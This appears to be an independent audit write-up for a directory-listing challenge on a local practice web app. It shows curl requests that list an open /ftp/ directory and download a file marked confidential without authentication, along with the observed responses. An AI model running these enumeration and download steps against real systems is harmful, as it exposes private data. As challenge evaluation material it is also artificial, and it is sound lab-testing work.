# H2 Independent Audit — directoryListingChallenge

**Hypothesis:** FTP directory listing is enabled and confidential files (e.g. `acquisitions.md`) are downloadable via `/ftp` without auth.  
**Auditor method:** Independent raw HTTP against live target (no verifier evidence consulted).  
**Target:** `http://localhost:3000`  
**Date:** 2026-08-03

## Reproduction steps (own design)

1. Unauthenticated `GET /ftp/` — expect directory index HTML if listing is enabled.
2. Unauthenticated `GET /ftp/acquisitions.md` — expect file body if download without auth works.
3. Confirm listing enumerates the confidential filename and that response has no auth challenge.

### Request 1 — directory listing

```bash
curl -sS -D - "http://localhost:3000/ftp/"
```

**Observed:**
- Status: `200 OK`
- `Content-Type: text/html; charset=utf-8`
- HTML title: `listing directory /ftp/`
- No `WWW-Authenticate` / redirect to login
- Listing includes (among others): `acquisitions.md`, `incident-support.kdbx`, `coupons_2013.md.bak`, `package.json.bak`, `eastere.egg`, etc.

Extracted hrefs from the index:

```
href="quarantine"
href="acquisitions.md"
href="announcement_encrypted.md"
href="coupons_2013.md.bak"
href="eastere.gg"
href="encrypt.pyc"
href="incident-support.kdbx"
href="legal.md"
href="package-lock.json.bak"
href="package.json.bak"
href="suspicious_errors.yml"
```

### Request 2 — confidential file download

```bash
curl -sS -D - "http://localhost:3000/ftp/acquisitions.md"
```

**Observed:**
- Status: `200 OK`
- `Content-Type: text/markdown; charset=UTF-8`
- `Content-Length: 909`
- No authentication required (also re-tested with empty `Cookie:` header → still 200)
- Body begins:

```markdown
# Planned Acquisitions

> This document is confidential! Do not distribute!

Our company plans to acquire several competitors within the next year.
...
```

## Verdict

**audited-confirmed**

Both halves of the claim hold under independent testing:
1. `/ftp/` serves an open directory listing (serveIndex-style HTML) without authentication.
2. Confidential file `acquisitions.md` is directly downloadable at `/ftp/acquisitions.md` without authentication, and the content is explicitly marked confidential.

## Notes

- Scope limited to gym `localhost:3000`.
- Did not read `evidence/H2.md` or any verifier reasoning.
- Source under `targets/` was not required; live HTTP alone was sufficient and conclusive.
